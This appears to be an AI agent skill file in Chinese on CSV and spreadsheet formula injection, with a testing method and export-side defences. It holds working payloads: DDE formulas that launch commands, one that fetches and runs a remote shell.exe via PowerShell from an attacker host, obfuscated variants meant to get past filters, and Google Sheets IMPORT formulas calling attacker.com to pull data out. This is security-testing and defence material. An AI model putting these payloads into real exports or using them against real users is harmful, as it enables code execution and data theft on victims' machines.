---
name: csv-formula-injection
description: >-
  CSV/电子表格公式注入（DDE、Excel/LibreOffice、Google Sheets IMPORT*）。当导出、导入或用户字段进入电子表格或报表工具时使用。
---

# SKILL: CSV 公式注入

> **AI LOAD INSTRUCTION**: 本技能涵盖 CSV 与电子表格场景中的公式/DDE 类注入、混淆、云表格原语以及安全测试方法。仅在**明确授权**的场景中使用；调用本地命令或发起远程请求的 payload 具有**实质性影响**——优先使用实验靶机并记录授权。若项目规则未允许客户端执行测试，切勿针对最终用户。

## 0. 快速开始

当单元格在 Excel、LibreOffice Calc 或类似软件中打开时，可能触发公式求值的字符（通常仅当该单元格被解释为公式时）：

```text
=
+
-
@
```

测试单元格可能如下所示：

```csv
name,value
test,=1+1
test,+1+1
test,-1+1
test,@SUM(1+1)
```

**路由提示**：测试 CSV 导出、后台报表或在电子表格中打开的用户数据时，优先检查这些前缀字符。

---

## 1. DDE 注入（EXCEL / LIBREOFFICE）

动态数据交换（DDE）与外部调用模式在历史上常被滥用于电子表格。以下示例用于**受控实验环境**复现：

```text
DDE("cmd";"/C calc";"!A0")A0
```

```text
@SUM(1+1)*cmd|' /C calc'!A0
```

```text
=2+5+cmd|' /C calc'!A0
```

```text
=cmd|' /C calc'!'A1'
```

PowerShell 风格的链式调用（仅限实验环境；将主机与 payload 替换为无害等价物）：

```text
=cmd|'/C powershell IEX(wget attacker_server/shell.exe)'!A0
```

---

## 2. 混淆

防御性解析器可能会剥离明显的模式；测试人员可尝试插入噪声和空白（仍仅在允许范围内）：

```text
AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c calc.exe'!A
```

`=` 后的多余空白：

```text
=         cmd|'/c calc.exe'!A
```

分散字符 / 异常间距（概念性模式——请按具体解析器调整）：

```text
=    C    m D    |'/c calc.exe'!A
```

`rundll32` 风格：

```text
=rundll32|'URL.dll,OpenURL calc.exe'!A
```

---

## 3. GOOGLE SHEETS

如果导出的数据随后在 **Google Sheets** 中打开，或表格从不受信任的 CSV 拉取数据，这些函数可能导致**出站请求**或**跨文档数据拉取**：

**数据外泄 / 探测（将 URL 替换为已授权的回调地址）：**

```text
=IMPORTXML("http://attacker.com/", "//a/@href")
```

其他高风险导入函数：

```text
=IMPORTRANGE("spreadsheet_url", "range")
=IMPORTHTML("http://attacker.com/table", "table", 1)
=IMPORTFEED("http://attacker.com/feed.xml")
=IMPORTDATA("http://attacker.com/data.csv")
```

记录执行了哪个函数，以及产生了哪些网络副作用。

---

## 4. 测试方法

1. **梳理 sink** —— 任何输出 **CSV、XLSX 或制表符分隔**结果的特性：后台导出、审计日志、用户名册、账单报表、搜索结果。
2. **追踪用户可控字段** —— 个人资料字段、工单标题、交易备注、标签、ZIP 导出中的文件名——任何回显已存储输入的列。
3. **注入公式前缀** —— 从无害算术（`=1+1`、`+1+1`）开始检测是否被求值；仅在规则允许时升级测试。
4. **在目标软件中打开** —— 匹配受害者工作流：Excel 桌面版、LibreOffice、Google Sheets 导入、区域特定的十进制分隔符。
5. **证据** —— 截图/捕获单元格显示的是计算结果、安全警告还是 DDE 提示；记录产品版本。

**注意**：聚焦于 `user input -> export -> opened in spreadsheet software` 这条链。

---

## 5. 防御

应用层与导出层的缓解措施：

- **前加单引号** —— 在许多电子表格应用中，开头的 `'` 会强制按**文本**解释：`'=cmd|...` 会按字面显示。
- **前加制表符** —— 某些处理管线在正确摄取时会把制表符前缀的字段视为非公式文本。
- **剥离或中和开头触发符** —— 在导出时移除或转义开头的 `=`、`+`、`-`、`@`（以及 Unicode 形近字符）。
- **CSV 编码** —— 使用一致的引号规则；校验列类型；避免未经净化就将原始公式字符串传入财务/报表模板。
- **用户教育** —— 没有相应策略时，不要启用外部数据 / DDE。

安全导出转换示例（概念性）：

```text
Input:  =1+1
Output: '=1+1   OR   \t=1+1   OR   (empty prefix) with escaped quotes per RFC 4180
```

**注意**：在关联业务导出、报表与 API 导出参数时，结合注入、业务逻辑和 API 安全技能一起使用。
